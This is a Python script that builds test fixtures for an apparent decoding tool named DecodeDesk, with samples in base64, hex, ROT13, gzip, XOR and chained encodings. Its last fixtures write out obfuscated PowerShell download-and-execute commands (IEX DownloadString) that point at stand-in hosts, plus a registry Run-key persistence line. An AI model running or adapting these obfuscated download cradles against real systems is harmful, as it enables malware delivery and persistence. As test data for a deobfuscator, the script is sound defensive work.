"""Regenerate DecodeDesk test fixtures deterministically."""

from __future__ import annotations

import base64
import gzip
import urllib.parse
import zlib
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
FIXTURES = ROOT / "tests" / "fixtures"


def write(name: str, data: bytes) -> None:
    (FIXTURES / name).write_bytes(data)


def main() -> None:
    FIXTURES.mkdir(parents=True, exist_ok=True)

    base64_text = (
        "Hello from DecodeDesk! Visit https://example.org/path for the report. "
        "SHA256 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08 "
        "mail analyst@example.org"
    )
    write("base64.txt", base64.b64encode(base64_text.encode()).decode().encode())

    base64url_text = (
        "Base64URL layer: token=~?>> https://example.org/a?b=1 and 99 bottles"
    )
    for suffix in ("", "?", ">>", "~~~", "?>>", "???", "a?b", ">>>"):
        candidate_text = base64url_text + suffix
        encoded = base64.urlsafe_b64encode(candidate_text.encode()).decode().rstrip("=")
        if "-" in encoded or "_" in encoded:
            write("base64url.txt", encoded.encode())
            break
    else:
        raise SystemExit("could not construct url-safe fixture")

    hex_text = (
        "Hex layer decoded: C:\\Windows\\Temp\\invoice.exe and "
        "https://example.org/hex"
    )
    write("hex.txt", hex_text.encode().hex().encode())

    url_text = (
        "URL layer: https://example.org/search?q=hello world&next=/admin "
        "from 198.51.100.7"
    )
    write(
        "url_encoded.txt",
        urllib.parse.quote(url_text, safe="").encode(),
    )

    html_text = (
        "&lt;div&gt;HTML layer&lt;/div&gt; email analyst@example.org &amp; "
        "https://example.org/html"
    )
    write("html_entities.txt", html_text.encode())

    decimal_text = "Hello from decimal char codes"
    write(
        "decimal_charcodes.txt",
        " ".join(str(ord(char)) for char in decimal_text).encode(),
    )

    octal_text = "Hello from octal char codes"
    write(
        "octal_charcodes.txt",
        " ".join("0" + format(ord(char), "o") for char in octal_text).encode(),
    )

    hex_escape_text = "Hello from hex escapes!"
    write(
        "hex_escapes.txt",
        "".join(f"\\x{ord(char):02x}" for char in hex_escape_text).encode(),
    )

    unicode_text = "Hello from unicode escapes"
    write(
        "unicode_escapes.txt",
        "".join(f"\\u{ord(char):04x}" for char in unicode_text).encode(),
    )

    rot13_text = "Hello from ROT13! The secret is hidden in layers."
    table = str.maketrans(
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
        "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm",
    )
    write("rot13.txt", rot13_text.translate(table).encode())

    reverse_text = "Hello from DecodeDesk! The reversed layer is now readable."
    write("reverse.txt", reverse_text[::-1].encode())

    gzip_text = b"Gzip layer decoded. Beacon: https://example.org/beacon?id=7"
    write("gzip.gz", gzip.compress(gzip_text, compresslevel=9, mtime=0))

    zlib_text = b"Zlib layer decoded. Host: update.example.net"
    write("zlib.zlib", zlib.compress(zlib_text, 9))

    xor_text = (
        b"XOR layer decoded: https://example.org/xor and "
        b"C:\\Users\\Public\\beacon.exe"
    )
    write("xor_single_byte.bin", bytes(byte ^ 0x9A for byte in xor_text))

    chain_text = (
        b"Nested payload: https://cdn.example.org/stage2.bin from 203.0.113.42"
    )
    write(
        "chain_b64_gzip.txt",
        base64.b64encode(gzip.compress(chain_text, compresslevel=9, mtime=0)),
    )

    chain_b64 = base64.b64encode(
        b"Hex then base64: https://example.org/nested and admin@example.net"
    )
    write("chain_hex_b64.txt", chain_b64.hex().encode())

    encoded_command = base64.b64encode(
        "IEX (New-Object Net.WebClient).DownloadString('http://malware.example.com/oneliner.ps1')".encode(
            "utf-16-le"
        )
    ).decode()
    one_liner = (
        "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand "
        + encoded_command
    )
    write(
        "chain_url_ps.txt",
        urllib.parse.quote(one_liner, safe="").encode(),
    )

    nested = (
        "IEX (New-Object Net.WebClient).DownloadString("
        "'http://backtick.example.org/stage2.ps1')"
    )
    nested_b64 = base64.b64encode(nested.encode("utf-16-le")).decode()
    backtick_script = (
        '& ("I`E`X") ([Convert]::FromBase64String(\'' + nested_b64 + "'))\n"
    )
    write("ps_backtick_iex.txt", backtick_script.encode())

    chars = "(New-Object Net.WebClient)"
    char_values = ",".join(f"0x{ord(char):02X}" for char in chars)
    char_script = (
        "& ([char]73 + [char]69 + [char]88) "
        "([char[]](" + char_values + ") -join '')\n"
        "$url = 'hXXp://char.example.net/stage2.ps1' -replace 'XX','tt'\n"
        "$reg = 'HKCU\\SoftwQQare\\Microsoft\\Windows\\CurrentVersion\\Run' "
        "-replace 'QQ',''\n"
        "$drop = 'C:\\Users\\Public\\updater.exe'\n"
    )
    write("ps_char_join.txt", char_script.encode())


if __name__ == "__main__":
    main()
